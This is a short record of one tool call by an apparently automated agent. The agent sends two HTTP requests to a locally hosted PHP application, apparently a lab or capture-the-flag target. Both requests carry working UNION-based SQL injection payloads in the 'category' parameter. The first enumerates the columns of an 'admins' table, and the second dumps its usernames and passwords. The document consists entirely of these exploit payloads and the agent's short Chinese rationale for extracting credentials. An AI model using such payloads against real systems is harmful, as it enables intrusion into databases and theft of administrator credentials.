# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"admins_cols","params":{"max-body-size":4096,"timeout":10,"url":"http://127.0.0.1:32986/index.php?category=Nature%27%20UNION%20SELECT%201,group_concat(column_name),3,4,5,6,7%20FROM%20information_schema.columns%20WHERE%20table_schema=database()%20AND%20table_name=0x61646d696e73--%20-"},"reason":"枚举 admins 表列名","tool_name":"do_http_request"},{"identifier":"admins_dump","params":{"max-body-size":4096,"timeout":10,"url":"http://127.0.0.1:32986/index.php?category=Nature%27%20UNION%20SELECT%201,concat(id,0x7c,username,0x7c,password),3,4,5,6,7%20FROM%20admins--%20-"},"reason":"尝试直接 dump admins 的 id/username/password","tool_name":"do_http_request"}],"identifier":"admins_columns_and_dump"}
```

